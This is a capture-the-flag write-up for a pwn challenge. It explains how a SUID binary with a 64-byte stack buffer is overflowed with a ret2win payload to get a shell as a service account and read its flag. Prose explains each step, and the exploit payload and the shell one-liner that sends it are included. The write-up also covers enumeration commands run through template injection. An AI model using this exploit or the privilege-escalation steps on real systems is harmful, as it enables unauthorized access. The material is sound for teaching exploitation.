# Uwagaki

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | pwn |
| Points | 100 (31 solves) |
| Flag | `HLB2026{...}` |

> Le pied que vous avez posé ne pèse presque rien. Le second drapeau appartient au compte de service, une marche plus haut. Montez la prendre.

Follows [Naisen](../../web/naisen/) in the mission *Overwrite*. Naisen ended with command execution on the `render` container as `ctfuser` (uid 10001), through a Jinja2 template. That's the "light foothold". The second flag belongs to the service account `svc` (uid 10002), one step higher.

## Looking around as `ctfuser`

Every command here runs through the Naisen template:

```sh
cat /etc/passwd                      # svc:x:10002:10002::/home/svc:/bin/sh
find / -perm -4000 -type f 2>/dev/null
# /usr/local/bin/report-packer   -rwsr-xr-x svc svc
ls -l /home/svc/flag.txt             # -r-------- svc
```

The `find` looks for **SUID** files: programs that run with the rights of their owner instead of the user who starts them. There's exactly one, `report-packer`, owned by `svc`. If we can make it run our code, that code runs as `svc` and can read the flag.

Checking the binary's protections: no PIE (it always loads at the same address), NX enabled (no running code from the stack), and no stack canary (nothing detects an overflow).

## The bug

`report-packer` asks for a template path and echoes it back. Disassembled, it does this:

```c
char buf[64];              // at rbp-0x40
read(0, buf, 0x100);       // reads up to 256 bytes
printf("modele empaquete: %s", buf);
```

The buffer is 64 bytes and `read` accepts 256: a stack buffer overflow. On x86-64, above the buffer come the saved frame pointer (8 bytes), then the **return address**. So the return address starts 64 + 8 = 72 bytes into our input. We confirmed it with the echo: the program printed exactly 72 bytes of padding followed by the address we injected.

## The win function

The binary contains a function that is never called normally:

```c
setreuid(geteuid(), geteuid());   // make svc our real uid too
setregid(getegid(), getegid());
execl("/bin/sh", "sh", NULL);
```

A SUID program has `svc` as its **effective** uid but keeps our **real** uid. `/bin/sh` drops privileges when the two differ, so the function first sets both to `svc`, then starts a shell. If we return into it, we get a shell as `svc`.

This is the simplest kind of stack exploit, a **ret2win**: no shellcode (NX would block it anyway), no gadget chain, no address leak, because the binary isn't PIE and the function's address is fixed.

## The wrong address

To find that address, we first copied the binary out through the Naisen template and opened it locally. It said `0x4011d2`. That address was wrong.

The copy was corrupted. The template's output is cut around 4 KB, and stray bytes appear where the chunks join. The whole local file was shifted by a few bytes, so every address in it was off. We read the bytes again **directly on the target**, without the template in between:

```sh
dd if=/usr/local/bin/report-packer bs=1 skip=<offset> count=<n> 2>/dev/null | od -tx1
```

The real address of the win function is `0x4011c6`.

## The exploit

The payload is 72 bytes of padding, then the address in little-endian:

```python
payload = b"A" * 72 + p64(0x4011c6)
```

Once the binary returns into the win function, `/bin/sh` starts as `svc` and reads its commands from the **same standard input**. So we send the payload, wait a moment for the shell to start, then send commands:

```sh
{ printf '<payload>'; sleep 0.7; echo 'id; cat /home/svc/flag.txt'; } \
  | /usr/local/bin/report-packer
```

- The braces group the three commands so their output goes into one pipe.
- `sleep 0.7` keeps our commands from being swallowed by `report-packer`'s own `read` before the shell exists.

One more detail, because of how we're running all this: the binary prints raw bytes (our injected address), and the Naisen template fails with a 500 error on non-printable output. We filtered the output down to printable characters before it went back through the template.

```text
uid=10002(svc) ...
HLB2026{...}
```
